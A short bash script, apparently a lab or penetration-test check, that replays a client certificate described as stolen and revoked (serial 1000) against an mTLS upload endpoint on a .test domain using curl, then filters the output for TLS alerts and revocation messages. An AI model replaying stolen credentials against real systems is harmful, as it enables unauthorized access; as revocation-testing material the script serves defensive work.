#!/bin/bash
echo "[*] Target: https://upload.dhrubotara.test/issuer/"
echo "[*] Mode: Replaying stolen REVOKED cert (serial=1000)"
echo "------------------------------------------------------------"
openssl x509 -in /opt/dhrubotara/client/branch01-revoked.crt -noout -serial -subject
echo "------------------------------------------------------------"
curl -sv --max-time 6 \
  --cert /opt/dhrubotara/client/branch01-revoked.crt \
  --key /opt/dhrubotara/client/branch01-revoked.key \
  https://upload.dhrubotara.test/issuer/ 2>&1 | grep -Ei "Connected to|SSL connection|TLSv1|alert|revoked|HTTP/|curl:"
